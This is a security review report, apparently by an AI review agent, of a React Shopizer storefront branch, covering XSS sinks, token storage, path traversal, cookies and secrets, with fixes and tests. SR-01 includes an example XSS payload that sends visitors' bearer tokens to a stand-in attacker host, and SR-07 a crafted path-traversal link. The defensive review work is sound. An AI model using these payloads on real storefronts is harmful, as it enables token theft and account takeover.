# Security review: experiment/cascade (Shopizer React storefront)

Reviewer: security-review subagent (claude-opus-5-5), 2026-12-21. Read-only review. This file is the only file it wrote.

## 1. Scope and method

- **Code:** `src/` at HEAD of `experiment/cascade` (commits `main..HEAD`, d7086fb … d4a997a), plus the deployment files in the **working tree** (they are uncommitted and another agent is still changing them): `Dockerfile`, `.dockerignore`, `conf/` (nginx), `env.sh`, `env.defaults`, `docker-entrypoint.d/40-env-config.sh`, `infra/main.bicep`, `infra/main.bicepparam` and `infra/main.parameters.json`. Findings on those files describe the working tree as of this review and need re-checking once that work is finished.
- **Secrets:** the review read the tracked files `.env`, `env-config.js` and `public/env-config.js`. It ran `git log --all -p` over those files. It also ran a regex sweep over the whole history (all branches; `package-lock.json`, CSS and SVG excluded) for these patterns: `AIza…`, `sk_live/sk_test`, `rk_live`, `AKIA…`, `-----BEGIN`, `xox[bp]-`, `ghp_`, and `secret|password|api_key = "…"`.
- **Sinks:** grep for `dangerouslySetInnerHTML`, `innerHTML`, `document.write`, `eval(`, `new Function`, `window.location`, `window.open`, `href={`, `navigate(`, `useParams`, `console.*`, `localStorage`, `Cookies`. The review then read every hit and traced each data source back to its API call.
- **Dynamic checks** (run outside the repo, in the session scratchpad):
  - `env.sh` was run with hostile values: `"`, `</script>`, backslashes and newlines. The output was then loaded in Node.
  - `react-router` `matchPath` and the WHATWG `URL` parser were run against an encoded `..%2F` route parameter.
- **Dependencies:** `npm audit --omit=dev` reported `found 0 vulnerabilities`. Full `npm audit` also reported `found 0 vulnerabilities`. Run on 2026-12-21.
- **Out of scope:** the Shopizer Java backend. Findings that depend on it are classified BACKEND/DESIGN.

Severity reflects impact on this storefront as deployed (a public SPA with a bearer token stored in `localStorage`).

## 2. Summary

| ID | Sev | Title | Class | Status |
|----|-----|-------|-------|--------|
| SR-01 | medium | Backend/CMS HTML rendered unsanitised via `dangerouslySetInnerHTML` (8 sinks) | FIX-NOW | Fixed in this branch (F-1: DOMPurify `sanitizeHtml`/`safeHtml` at all 8 sinks) |
| SR-02 | medium | Bearer token stored in `localStorage` (readable by any XSS); no httpOnly session | BACKEND/DESIGN | Open: backend-design (token still in `localStorage`) |
| SR-03 | low | Token also persisted a second time in `redux_localstorage_simple` (`userData.token`), although it is never read from there | FIX-NOW | Fixed in this branch (F-2: `setUser` strips `token`) |
| SR-04 | medium | No Content-Security-Policy (and no HSTS / Permissions-Policy) on the nginx responses | FIX-NOW (baseline), BACKEND/DESIGN (full script/connect policy) | Fixed in this branch (baseline CSP/HSTS/Permissions-Policy, F-3); Open: backend-design (full script/connect CSP) |
| SR-05 | medium | `APP_NUVEI_SECRET` is part of the public runtime config (env.defaults → env-config.js → every visitor); Nuvei checkout is a client-side form with a hard-coded HASH | FIX-NOW (remove the key), BACKEND/DESIGN (Nuvei flow) | Fixed in this branch (F-4: key removed, `env.sh` refuses `*SECRET*`/`sk_`/`rk_`); Open: backend-design (server-side Nuvei flow) |
| SR-06 | medium | Four Google API keys in git history (removed from HEAD) | BACKEND/DESIGN (rotate/restrict; history rewrite not permitted) | Open: owner action (revoke/restrict keys; history not rewritten) |
| SR-07 | low | Route params concatenated unencoded into API paths → `..%2F` path traversal to other authenticated API endpoints | FIX-NOW | Fixed in this branch (F-5: `encodeURIComponent` on route params) |
| SR-08 | low | Idle timeout configured (30 min) but `onIdle` is a no-op; 401 responses do not clear the token | BACKEND/DESIGN (product decision) | Open: backend-design (product decision on idle logout / 401 handling) |
| SR-09 | low | Cart cookie: no `Secure`/`SameSite`, ~231-day lifetime, and `cookies.remove()` without `path` does not delete it (cart survives logout) | FIX-NOW | Fixed in this branch (F-6: `sameSite`/`secure`, 180 days, `path:"/"` on remove, correct localStorage key) |
| SR-10 | low | `console.log` of API responses, cart parameters, cart cookie id and checkout postcode in production bundle | FIX-NOW | Fixed in this branch (F-7: esbuild `pure` drops `console.log`/`console.debug` in production builds) |
| SR-11 | low | Committed `public/env-config.js` differs from `.env`/`env.defaults` (ships Stripe docs test key `pk_test_TYoo…`) | FIX-NOW | Fixed in this branch (F-8: `public/env-config.js` regenerated from `env.defaults`, parity test) |
| SR-12 | info | Defence in depth: axios instance allows absolute URLs (the token would be sent to any absolute URL passed as `action`) | FIX-NOW | Fixed in this branch (F-9: `allowAbsoluteUrls:false`) |
| SR-13 | info | `env.sh` escaping verified: env values cannot break out of the JS string | ACCEPTED | Accepted |
| SR-14 | info | Stripe key is publishable-only usage (`loadStripe`), no secret key anywhere | ACCEPTED | Accepted |
| SR-15 | info | Bicep: `@secure` params + Container App `secretRef`; ingress HTTPS-only; ACR admin disabled, MI pull | ACCEPTED | Accepted |
| SR-16 | info | Source maps not emitted; service worker only unregisters; npm audit 0 | ACCEPTED | Accepted |
| SR-17 | info | `SubscribeEmail` uses `dangerouslySetInnerHTML` for static strings (one renders `[object Object]`) | FIX-NOW (cosmetic/hygiene) | Fixed in this branch (F-10) |

No critical or high findings. No secret was found at HEAD.

## 3. Detailed findings

### SR-01: Unsanitised backend HTML via dangerouslySetInnerHTML (medium)

*Severity rationale:* this is stored XSS on every visitor. Its main impact is theft of the `localStorage` token (SR-02), which leads to account takeover. Exploiting it requires write access to product or CMS content in the Shopizer backend: a merchant admin, a compromised admin account, or a second backend flaw. It is not reachable by anonymous users.

| Sink | Data source (API) | Attacker-controllable? |
|---|---|---|
| `src/components/product/ProductDescriptionInfo.js:150` | `product.description.description` (products API) | Merchant/admin product editor |
| `src/components/product/ProductModal.js:219` | same | same |
| `src/components/product/ProductGridListSingle.js:186` | same (listing) | same |
| `src/wrappers/product/ProductDescriptionTab.js:92` | same | same |
| `src/pages/content/Content.js:56` | `content/pages/{id}` → `description.description` | CMS page editor |
| `src/components/header/HeaderTop.js:44` | `content/boxes/headerMessage` (rendered on every page) | CMS box editor |
| `src/components/hero-slider/HeroSliderSingle.js:20` | home-page content box `sliderText.description.description` | CMS box editor |
| `src/pages/other/Checkout.js:1218` | `content/boxes/agreement` (`Checkout.js:682`) | CMS box editor |

Customer-controlled data is **not** rendered as HTML. Reviews are rendered as text (`ProductDescriptionTab.js:154` `{a.description}`). The search term (`SearchProduct.js:19,46`) is sent only in the request body. Order and profile data are rendered as text.

Other sinks checked, with no issue:
- `innerHTML`, `document.write`, `eval` and `new Function` have no hits in `src/`.
- The only `href={…}` with data are `mailto:` + merchant email (`Contact.js:128`) and a commented-out `affiliateLink`.
- There are no `window.location` assignments from params; only `reload()` is used.
- Every `navigate()` target is an internal path built from constants or backend `friendlyUrl`, so there is no open redirect.

*Evidence:* `<p dangerouslySetInnerHTML={{ __html: product.description.description }}></p>`

*Exploit:* a content editor, or anyone holding a stolen admin session, sets the header message to `<img src=x onerror="fetch('//evil/?t='+localStorage.token)">`. Every storefront visitor then leaks their bearer token.

*Fix:* add a single shared sanitiser (DOMPurify) and use it at every sink. See Fix list F-1.

### SR-02: Bearer token in localStorage (medium, BACKEND/DESIGN)

*Severity rationale:* any XSS (SR-01, or a compromised dependency) can read the token. The token is valid until the backend expires it.

- Write: `src/pages/other/LoginRegister.js:186` and `:265`, `setLocalData('token', response.token)`.
- Read and send: `src/util/webService.js:41-45`. The interceptor sets `Authorization: Bearer <token>`.
- Logout: `src/components/header/IconGroup.js:78-82` `setUser(''); setLocalData('token',''); deleteAllFromCart()`. Account delete does the same: `MyAccount.js:652-655`. The token is overwritten with `''`, not removed, which is functionally equivalent because the interceptor checks truthiness. There is no server-side revocation call. The JWT remains valid server-side until expiry.

*Fix (design):* move to an httpOnly, Secure, SameSite session cookie issued by the backend, with CSRF protection. This needs Shopizer API changes. Until then, SR-01 and SR-04 are the mitigations.

### SR-03: Token duplicated into the persisted Redux state (low, FIX-NOW)

*Severity rationale:* this adds no new exposure beyond SR-02, because the token sits in the same `localStorage`. It does add a second copy, which survives in places people do not expect (for example, in persisted-state dumps).

- `src/redux/store.js:12-22`: `save()` with no `states` option persists the **whole** state under `redux_localstorage_simple`.
- `LoginRegister.js:185` and `:264`: `setUser(response)`. `response` is the login/register response, which contains `id` and `token`, so `userData.token` is persisted.
- `userData.token` is never read: `grep userData\.` shows only `userData.id` (`ProductDescriptionTab.js:38`, `MyAccount.js:537,580`). Everything else tests only truthiness.
- Other PII persisted in `localStorage`: `loginEmail` (only with "remember me"), `order-email` (`Checkout.js:629`), cart contents, and `userData.id`. All of these are acceptable for a storefront.

*Fix:* F-2.

### SR-04: No CSP / HSTS (medium)

*Severity rationale:* without a CSP, nothing limits the blast radius of SR-01. The token is exfiltrable to any origin, and injected `<script src>` loads.

- `conf/snippets/security-headers.conf` (working tree) sets only `X-Content-Type-Options`, `Referrer-Policy` and `X-Frame-Options: SAMEORIGIN`. It is included correctly in every `location` that has its own `add_header`; `/50x.html` inherits the server-level headers.
- No `Content-Security-Policy`, no `Strict-Transport-Security`, no `Permissions-Policy`.
- Third parties a full CSP would have to allow:
  - Stripe (`js.stripe.com`, Stripe iframes);
  - Google Maps (`maps.googleapis.com`, `maps.gstatic.com`, used by `LocationMap` on `/contact`);
  - Google Fonts (`src/assets/scss/_common.scss:8`);
  - `testpayments.nuvei.com` (iframe form);
  - the runtime `APP_BASE_URL` for `connect-src` and backend-hosted product images (`img-src`).

  `APP_BASE_URL` is known only at container start, so a strict policy would have to be rendered at startup.
- `index.html` has no inline scripts (`/env-config.js` plus the module entry), so `script-src` without `'unsafe-inline'` is feasible. React `style={…}` attributes require `style-src 'unsafe-inline'`.

*Fix:* F-3 adds a baseline that cannot break the app: `object-src 'none'; base-uri 'self'; frame-ancestors 'self'`, plus HSTS. A full `script-src`/`connect-src` policy should be designed and tested with the Stripe and Maps flows before enforcement (BACKEND/DESIGN). Do not ship a `Content-Security-Policy-Report-Only` header: its violations are written to the console and would fail the smoke test's "no console errors" check.

### SR-05: APP_NUVEI_SECRET in the public runtime config; client-side Nuvei form (medium)

*Severity rationale:* the value is empty everywhere today, so nothing leaks now. However, the config surface invites an operator to set a payment secret, and anything set there is published to every visitor.

- `env.defaults:8`, `.env:9`, `public/env-config.js:9`, `env-config.js:9` and `src/setupTests.js:15` all define `APP_NUVEI_SECRET`. `env.sh` writes every key in the defaults file into `env-config.js`, which is served with `Cache-Control: no-store` but is public.
- **The frontend never reads it.** `grep -rn NUVEI src` finds only `setupTests.js` and `Checkout.js:1237` (`APP_PAYMENT_TYPE === 'NUVEI'`).
- `src/pages/other/Checkout.js:1237-1260` renders `<iframe srcDoc='<form action="https://testpayments.nuvei.com/merchant/paymentpage" …>'`. The form has empty `TERMINALID`, `ORDERID`, `CURRENCY` and `AMOUNT` fields, a hard-coded `DATETIME` of `22-01-2021:10:43:01:200`, and a hard-coded 128-hex `HASH`. It is a non-functional placeholder. A working Nuvei hosted-payment-page integration needs `HASH = sha512(terminal + order + amount + datetime + secret)`. That hash must be computed server-side; if it were computed in the browser, the secret would be exposed and any visitor could sign arbitrary amounts.
- `infra/main.bicep` already warns "DO NOT SET" and stores the value as a `@secure` Container App secret, but it is still injected into `env-config.js`.
- A `srcdoc` iframe without `sandbox` runs with the parent's origin. The content is static, so this is not exploitable today.

*Fix:* F-4 removes the key from the frontend config surface; behaviour is unchanged because it is unused. The Nuvei flow itself (server-side order/hash endpoint, then a redirect or POST to Nuvei) is BACKEND/DESIGN. Until it is built, `APP_PAYMENT_TYPE=NUVEI` should be documented as unsupported.

### SR-06: Google API keys in git history (medium, BACKEND/DESIGN)

*Severity rationale:* these are browser (Maps/Geocoding) keys, so they are public by design. If they are unrestricted, however, they allow billing abuse, and the review cannot verify that they have been revoked or restricted.

| Key (prefix) | Introduced / removed | File |
|---|---|---|
| `AIzaSyB2D8wr…` | 953a551 (2020-12-06) / 71771c5 (2021-01-11) | `src/components/contact/LocationMap.js` (`apiKey:`) |
| `AIzaSyCOWHYb…` | 525d8ef (2020-12-23) / 061c2c2 (2021-02-09) | `Geocode.setApiKey(...)` |
| `AIzaSyCJ1CJ9…` | eadbd8b (2021-01-04) / 3174db4 (2021-01-08) | `.env` `REACT_APP_MAP_API_KEY` |
| `AIzaSyCotD6g…` | 508a67d / 0cbf7ec (2021-02-11) | `.env` `REACT_APP_MAP_API_KEY` |

- No key is present at HEAD or on `main`.
- Nothing else matched in the history sweep: no `sk_live`/`sk_test`, AWS keys, private keys or tokens.
- Removed backend URLs (`aws-demo.shopizer.com:8080`, `99.79.1.102:8080`) are not secrets.

*Fix:* the key owner should revoke the keys or confirm they are restricted by HTTP referrer and by API. Rewriting history is not permitted under this branch's rules, and the upstream repository is public anyway. New keys should be supplied only through `APP_MAP_API_KEY` at deploy time and restricted by referrer.

### SR-07: Path traversal via unencoded route params (low, FIX-NOW)

*Severity rationale:* an attacker-crafted link makes the victim's browser call a different authenticated API path, with the victim's token attached. The attacker cannot read the response, and the only state-changing call in the affected set requires the victim to submit a form. This is a confused-deputy issue, not data theft.

*Verified:* `matchPath('/customer/:code/reset/:id', '/customer/DEFAULT/reset/..%2F..%2F..%2Fauth%2Fcustomer')` returns `id = "../../../auth/customer"`. Then `new URL('…/api/v1/customer/DEFAULT/reset/../../../auth/customer')` resolves to `…/api/v1/auth/customer`.

Affected sites:
- `src/pages/other/ResetPassword.js:63`: GET `customer/{code}/reset/{id}` (runs on page load).
- `src/pages/other/ResetPassword.js:~106`: POST `customer/{code}/password/{id}` with the new password.
- `src/pages/other/OrderDetails.js:38`: GET `auth/orders/{id}`.
- Lower risk: `Content.js:24` (`contentID` from Redux), `ProductDetail.js:29,42` and `Category.js:120,137,149`. These ids come from Redux/navigation, but the same concatenation pattern applies.

*Exploit:* the victim, while logged in, clicks `https://shop/customer/DEFAULT/reset/..%2F..%2F..%2F<other endpoint>`. The page silently issues an authenticated GET to that endpoint.

*Fix:* F-5.

### SR-08: Idle logout disabled; 401 does not clear session (low, BACKEND/DESIGN)

- `src/components/header/IconGroup.js:29` sets `timeout = 1000*60*30`. `useIdleTimer` is wired at `:123-130`, but `onIdle` (`:91-93`) contains only `// logout()`. `onAction`/`onActive` write `session` to `localStorage`, and nothing reads it (the reader at `:43-50` is commented out).
- `src/util/webService.js`: the response interceptor treats 401 like every other error and does not clear the token. `IconGroup.getProfile` (`:57-67`) clears it only when the profile call fails on mount.
- Logging out on idle is a product decision, because it changes behaviour for legitimate users. The real session lifetime is the backend JWT expiry.

*Recommendation:* decide on an idle policy. If it is adopted, call the existing `logout()` from `onIdle`. Add a 401 handler in the response interceptor that removes the token and resets `userData`.

### SR-09: Cart cookie flags and deletion (low, FIX-NOW)

- `src/redux/actions/cartActions.js:103`: `cookies.set(cart_cookie, id, { path: '/', maxAge: 20000000 })`. There is no `secure` and no `sameSite` flag, and the lifetime is about 231 days (the comment says "6 months").
- `src/redux/reducers/cartReducer.js:67` and `:89`: `cookies.remove(cart_cookie)` is called **without** `{ path: '/' }`. A cookie set with `path=/` is not removed when this runs on a deeper route such as `/my-account` or `/product/x`. As a result, the cart id survives logout and account deletion and is restored at next start (`App.js:55-61`). On a shared computer the next visitor inherits the previous cart.
- `cartReducer.js:90` calls `removeLocalData(cart_cookie1)`, which uses the cookie name, not `GET_SHOPIZER_CART_ID`. As a result, the `localStorage` cart id written at `cartActions.js:104` is not cleared on logout.
- The cart code is a bearer reference to an anonymous cart, which is low-value data.

*Fix:* F-6.

### SR-10: Debug logging in production (low, FIX-NOW)

Active `console.log` calls, all in the production bundle:
- `App.js:59`: the cart cookie id.
- `LoginRegister.js:200,204,206`: the authenticated cart response and cart code.
- `cartActions.js:24,30,130,144`: item, SKU and full cart parameters.
- `Checkout.js:701`: postal, country and zone code.
- `Content.js:17,28` and `ProductDetail.js:33`: full API responses.
- Also `Cart.js:118,127`, `MyAccount.js:639`, `RecentOrder.js:51`, `OrderDetails.js:49`, `ResetPassword.js:116`, `userAction.js:53,86`.

No password or token is logged: the review checked every active `console.*`.

*Fix:* F-7.

### SR-11: Committed public/env-config.js out of sync (low, FIX-NOW)

- `public/env-config.js:12` contains `APP_STRIPE_KEY: "pk_test_TYooMQauvdEDq54NiTphI7jx"`, Stripe's public documentation sample key, while `.env` and `env.defaults` have it empty.
- `vite build` copies `public/` into `build/`. The Docker image regenerates the file at start (`docker-entrypoint.d/40-env-config.sh`), but any static deployment that skips `env.sh` (for example, the smoke test serving `build/`) ships this value.
- The key is not a secret. The issue is that the committed runtime config does not match the declared defaults.

*Fix:* F-8.

### SR-12: axios absolute-URL hardening (info, FIX-NOW)

`src/util/webService.js:7`: `axios.create({ baseURL: BASE_URL })`. The request interceptor adds the bearer token to every request this instance makes. If an `action` ever became an absolute URL (for example, a future backend-supplied link), axios would ignore `baseURL` and send the token to that host. No current caller does this, because every `action` starts with a constant path segment. axios 1.22 supports `allowAbsoluteUrls: false`.

*Fix:* F-9.

### SR-13: env.sh escaping (info, ACCEPTED)

Run with `APP_X='a"; alert(1); //'`, `APP_Y='</script><script>alert(2)</script>'`, backslashes and an embedded newline. The output was:
- `"a\"; alert(1); //"`
- `"\u003c/script>…"`
- `"line1\nline2"`

All of it parses back to the exact input values. Keys are restricted to `[A-Za-z_][A-Za-z0-9_]*`, and control characters are stripped. U+2028/2029 are legal in JS string literals (ES2019). **No breakout is possible.** Re-verify if `env.sh` changes again.

### SR-14: Stripe key usage (info, ACCEPTED)

`Checkout.js:31` calls `loadStripe(window._env_.APP_STRIPE_KEY)`, and `Checkout.js:526` calls `stripe.createToken(card)`, which creates a card token client-side and posts it to the backend (`paymentToken`). This is a correct publishable-key-only design. No `sk_` key exists at HEAD or in history. `infra/main.bicep` documents that only `pk_` keys belong in this parameter.

### SR-15: Bicep (info, ACCEPTED)

- `appMapApiKey` and `appNuveiSecret` are `@secure()` and go to Container App `secrets` with `secretRef`. Nothing secret appears in outputs. The parameter files contain only empty values.
- Ingress: `external: true`, `allowInsecure: false`.
- ACR: `adminUserEnabled: false`, pull through a user-assigned managed identity with AcrPull.
- Log Analytics `listKeys()` is the standard environment wiring.
- Comments correctly state that both "secure" values still end up public in `env-config.js`. After F-4, the `appNuveiSecret` parameter and secret should be deleted.

### SR-16: Build output, service worker, dependencies (info, ACCEPTED)

- `vite.config.js` does not set `build.sourcemap`. The Vite default is `false`, and `build/assets` contains 0 `.map` files.
- `src/index.js:25` calls `serviceWorker.unregister()` only; no service worker is registered, so there is no cache-poisoning surface.
- `npm audit --omit=dev` and `npm audit` both reported 0 vulnerabilities.
- The `Dockerfile` (working tree) runs as uid 101 with a multi-stage build, and `.dockerignore` excludes `.env*`.

### SR-17: Static strings through dangerouslySetInnerHTML (info, FIX-NOW)

- `src/components/footer/sub-components/SubscribeEmail.js:92,100` and `src/components/newsletter/SubscribeEmail.js:78` pass constant strings, so they are not exploitable.
- `src/components/newsletter/SubscribeEmail.js:84` passes `{ __html: { confirmationPlaceHolder } }`, an object, so it renders `[object Object]`.

*Fix:* F-10.

## 4. Fix list for this branch (FIX-NOW)

Each item is independent. Run `npm test` and `npm run build` after each one. None of them changes behaviour for legitimate users, except F-6, which makes cart deletion actually work as the code intends.

### F-1: Sanitise all backend HTML (SR-01)

1. `npm install dompurify` (runtime dependency; v3 ships its own types). `npm audit --omit=dev` must stay at 0.
2. New file `src/util/sanitize.js`:
   ```js
   import DOMPurify from "dompurify";
   // Sanitise backend/CMS HTML before it is rendered with dangerouslySetInnerHTML.
   export function sanitizeHtml(html) {
     if (typeof html !== "string" || html === "") return "";
     return DOMPurify.sanitize(html, { USE_PROFILES: { html: true } });
   }
   // Convenience for JSX: <p dangerouslySetInnerHTML={safeHtml(x)} />
   export const safeHtml = html => ({ __html: sanitizeHtml(html) });
   ```
   `USE_PROFILES: { html: true }` keeps normal formatting markup (p, b, a, img, lists, tables) and strips `<script>`, event handlers, `javascript:` URLs, `<iframe>`, `<svg>` and `<math>`.
3. Replace the sinks, keeping the existing string transformations and running them *before* sanitising:

   | File:line | Change to |
   |---|---|
   | `ProductDescriptionInfo.js:150` | `dangerouslySetInnerHTML={safeHtml(product.description.description)}` |
   | `ProductModal.js:219` | the same |
   | `ProductGridListSingle.js:186` | the same |
   | `ProductDescriptionTab.js:92` | the same |
   | `Content.js:56` | `safeHtml(contentDetails.description.description)` |
   | `HeaderTop.js:44` | `safeHtml(message.replace("]]>", ""))` |
   | `HeroSliderSingle.js:20` | `safeHtml(sliderText.description.description.replace(/>]]/g, "&gt;"))` |
   | `Checkout.js:1218` | `safeHtml(agreementData.replace(/>]]/g, "&gt;"))` |
4. Guard: after the change, `grep -rn "dangerouslySetInnerHTML={{" src` must return only the SubscribeEmail lines, or nothing once F-10 is applied.
5. Test `src/util/sanitize.test.js` (Vitest, jsdom):
   - `sanitizeHtml('<p>ok<img src=x onerror=alert(1)><script>alert(2)</script><a href="javascript:alert(3)">l</a></p>')` contains `<p>ok` and `<img src="x">`, and contains none of `onerror`, `<script` or `javascript:`.
   - `sanitizeHtml('<b>bold</b> <a href="/x">x</a>')` returns its input unchanged.
   - `sanitizeHtml(undefined)`, `sanitizeHtml(null)` and `sanitizeHtml('')` all return `''`.
   - A component test: render `HeaderTop` (or `Content`) with WebService mocked to return `description.description = '<img src=x onerror="window.__xss=1">'`, then assert `window.__xss` is undefined and `container.querySelector('[onerror]')` is null.

### F-2: Do not persist the token in Redux (SR-03)

- `src/redux/actions/userAction.js`, `setUser`: strip the token before dispatching. Leave `''` and other falsy values untouched so logout still works:
  ```js
  export const setUser = (data) => {
      const payload = data && typeof data === "object" ? (({ token, ...rest }) => rest)(data) : data;
      return async dispatch => { dispatch({ type: SET_USER, payload }); };
  };
  ```
  `userData.token` has no readers (verified). `localStorage.token` remains the single source the axios interceptor reads.
- Test (`src/redux/actions/userAction.test.js`): dispatch `setUser({ id: 7, token: "t" })` through `makeStore(undefined, { persist: true })`. Then assert that `store.getState().userData.userData` equals `{ id: 7 }` and that `localStorage.getItem("redux_localstorage_simple")` does not contain `"token"`. Also assert that `setUser('')` yields `userData === ''`.

### F-3: Baseline CSP and HSTS in nginx (SR-04)

Coordinate with the agent editing `conf/`. Append to `conf/snippets/security-headers.conf`, which is included in every location:
```nginx
add_header Content-Security-Policy "object-src 'none'; base-uri 'self'; frame-ancestors 'self'" always;
add_header Strict-Transport-Security "max-age=31536000" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
```

Notes:
- These directives do not restrict scripts, styles, images, connections or frames, so Stripe, Maps, Fonts, Nuvei and the backend keep working.
- `frame-ancestors 'self'` matches the existing `X-Frame-Options: SAMEORIGIN`.
- HSTS is ignored by browsers over plain HTTP, so local `http://` runs are unaffected. Container Apps ingress is HTTPS-only. Omit `includeSubDomains` because the custom domain is unknown.
- The `Permissions-Policy` deliberately does not mention `payment`, so Stripe is unaffected.

Test:
- Extend `scripts/smoke-test.sh` / `tests/smoke/smoke.spec.js` for the static or Docker run behind nginx. Assert that the `/` response has a `content-security-policy` header containing `object-src 'none'` and that the existing no-console-error checks still pass on all routes, including checkout.
- Where Docker is unavailable, `nginx -t` in the image build covers syntax.
- The full `script-src`/`connect-src` policy is not part of this branch: it needs startup-time rendering of `APP_BASE_URL` and a Stripe/Maps test pass (BACKEND/DESIGN).

### F-4: Remove APP_NUVEI_SECRET from the frontend config surface (SR-05)

1. Delete the `APP_NUVEI_SECRET=` line from `env.defaults` and `.env`, and the `APP_NUVEI_SECRET: "",` line from `public/env-config.js`, `env-config.js` and `src/setupTests.js`. Coordinate with the agent editing `env.defaults`.
2. `infra/main.bicep`: remove the `appNuveiSecret` parameter, `hasNuveiSecret`, the `app-nuvei-secret` secret entry and the `APP_NUVEI_SECRET` env entry. Remove `appNuveiSecret` from `infra/main.bicepparam` and `infra/main.parameters.json`, and update `infra/README.md` and `README.md` if they mention it.
3. Optional hardening in `env.sh`: refuse to publish keys whose name matches `*SECRET*`, or an `APP_STRIPE_KEY` that starts with `sk_` or `rk_`. In either case, print a message to stderr and write `""` instead.
4. Add a comment at `Checkout.js:1237`: `// NUVEI: placeholder only; HASH must be generated server-side (see docs/migration/security-review.md SR-05)`.
5. Tests:
   - Run `grep -rn NUVEI_SECRET . --exclude-dir=node_modules --exclude-dir=.git --exclude-dir=docs` and expect nothing.
   - Shell test (or a Vitest test that spawns `sh env.sh` with a temporary defaults file): generated `env-config.js` contains no `SECRET` key.
   - Existing tests stay green.

### F-5: Encode route params in API paths (SR-07)

- `src/pages/other/ResetPassword.js`: `constant.ACTION.CUSTOMER + encodeURIComponent(storeCode) + '/' + constant.ACTION.RESET + encodeURIComponent(resetID)`. Make the same change for the `PASSWORD` POST (~line 106).
- `src/pages/other/OrderDetails.js:38`: `… + constant.ACTION.ORDERS + encodeURIComponent(orderID)`.
- Hardening, same pattern: `Content.js:24` (`contentID`), `ProductDetail.js:29,42` (`productID`) and `Category.js:120,137,149` (`categoryid`).
- `encodeURIComponent` is the identity for normal ids and codes (alphanumerics, `-`, `_`), so legitimate URLs do not change.
- Test (`src/pages/other/ResetPassword.test.js`): mock `WebService.get`, render the route `/customer/DEFAULT/reset/..%2F..%2Fauth%2Fcustomer` inside a `MemoryRouter` with the real `<Route path="/customer/:code/reset/:id">`, and assert that `WebService.get` was called with `'customer/DEFAULT/reset/..%2F..%2Fauth%2Fcustomer'`. The `%2F` must still be encoded and the string must contain no literal `../`.

### F-6: Cart cookie flags and deletion (SR-09)

- `src/redux/actions/cartActions.js:103`:
  ```js
  cookies.set(cart_cookie, id, { path: '/', maxAge: 15552000, sameSite: 'lax', secure: window.location.protocol === 'https:' });
  ```
  15552000 seconds is 180 days, which matches the existing "6 months" comment. `secure` is conditional so that `http://localhost` keeps working.
- `src/redux/reducers/cartReducer.js:67` and `:89`: `cookies.remove(cart_cookie, { path: '/' })` (and `cart_cookie1`).
- `cartReducer.js:90`: change `removeLocalData(cart_cookie1)` to `removeLocalData(GET_SHOPIZER_CART_ID)`, importing it from `../actions/cartActions` (it is already imported if `:68` uses it; check the imports).
- Test (extend `src/redux/reducers/cartReducer.test.js`):
  - Set `document.cookie = 'DEFAULT_shopizer_cart=abc; path=/'` and `localStorage.GET_SHOPIZER_CART_ID = 'abc'`, then `window.history.pushState({}, '', '/my-account')`.
  - Reduce `DELETE_ALL_FROM_CART` and assert that `document.cookie` no longer contains `DEFAULT_shopizer_cart` and that `localStorage.getItem('GET_SHOPIZER_CART_ID')` is null.
  - Separately, assert that `setShopizerCartID('x')` writes a cookie readable via `new Cookies().get(...)`. jsdom does not expose `SameSite`, so attribute presence is covered by code review.

### F-7: Strip debug logging from production (SR-10)

Prefer deleting the listed `console.log` lines; keep `console.error` in `catch` blocks where it is useful.

Alternative with no source churn: in `vite.config.js`, add `esbuild: { …existing, pure: mode === 'production' ? ['console.log', 'console.debug'] : [] }`. This requires converting the config to the `defineConfig(({ mode }) => …)` form. Do not use `drop: ['console']`, which would also drop `console.error`.

Test: after `npm run build`, run `grep -c "cookie !!!" build/assets/*.js` and `grep -c "Cart parameters" build/assets/*.js`. Both must return 0. Add this as a step in `scripts/smoke-test.sh`.

### F-8: Bring the committed runtime config in line with the defaults (SR-11)

- Regenerate `public/env-config.js` from the defaults: run `sh env.sh env.defaults public/env-config.js`, after F-4. It will then contain `APP_STRIPE_KEY: ""`.
- Keep `env-config.js` (root) consistent in the same way, or untrack it: it is generated.
- Test: a Vitest test that parses `env.defaults` and `public/env-config.js` (evaluate it with `globalThis.window = {}`) and asserts identical keys and values.

### F-9: Disallow absolute URLs on the authenticated axios instance (SR-12)

- `src/util/webService.js:7`: `axios.create({ baseURL: BASE_URL, allowAbsoluteUrls: false })`.
- Test (extend `src/util/webService.test.js`): with a token stored, call `http.get('https://evil.example/x')` through the adapter mock already used in that file. Assert that the request URL starts with `window._env_.APP_BASE_URL` (the absolute URL is appended to `baseURL`, not used as-is), or that the call does not reach `evil.example`.

### F-10: Remove dangerouslySetInnerHTML for static strings (SR-17)

- `src/components/footer/sub-components/SubscribeEmail.js:92,100` and `src/components/newsletter/SubscribeEmail.js:78`: use the string as JSX children, for example `<div style={…}>Error</div>`.
- `src/components/newsletter/SubscribeEmail.js:84`: `<div style={…}>{confirmationPlaceHolder}</div>`. This fixes the `[object Object]` output.
- Test: render the newsletter `SubscribeEmail` in the success state and assert that the text equals the `confirmationPlaceHolder` prop and does not contain `[object Object]`.

## 5. Not fixable in this branch (BACKEND/DESIGN)

- **SR-02:** move the token to an httpOnly cookie, add a server-side logout/revocation endpoint, and use short JWT expiry with refresh.
- **SR-04 (full CSP):** an enforced `script-src 'self' https://js.stripe.com https://maps.googleapis.com …; connect-src 'self' <APP_BASE_URL> https://api.stripe.com https://maps.googleapis.com; frame-src https://js.stripe.com https://hooks.stripe.com https://testpayments.nuvei.com; img-src 'self' data: <APP_BASE_URL> https://maps.gstatic.com https://*.googleapis.com; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com`. It must be rendered at container start (nginx `envsubst` template) and tested against the Stripe and Maps flows.
- **SR-05:** a server-side Nuvei hash/order endpoint. Until it exists, do not offer `APP_PAYMENT_TYPE=NUVEI`.
- **SR-06:** revoke or restrict the four historical Google keys in the Google Cloud console.
- **SR-08:** an idle-logout policy and 401 handling (product decision).

## 6. Status after implementing the fix list (2026-12-21)

All ten FIX-NOW items (F-1 to F-10) are implemented on `experiment/cascade` with tests (Vitest 78 tests; smoke 6/6 dev, prod and behind nginx; `npm audit --omit=dev`: 0 vulnerabilities).

Deviations from the specification above, found while verifying:

- **F-3, Permissions-Policy:** `geolocation=()` was changed to `geolocation=(self)`. The storefront calls `navigator.geolocation` on every page load (`getCurrentLocation` in the header) and in checkout. With `geolocation=()` Chromium logs a console error ("Permissions policy violation: Geolocation access has been blocked"), which the smoke test (correctly) reports, and the "use my location" feature breaks. `camera=()` and `microphone=()` are kept.
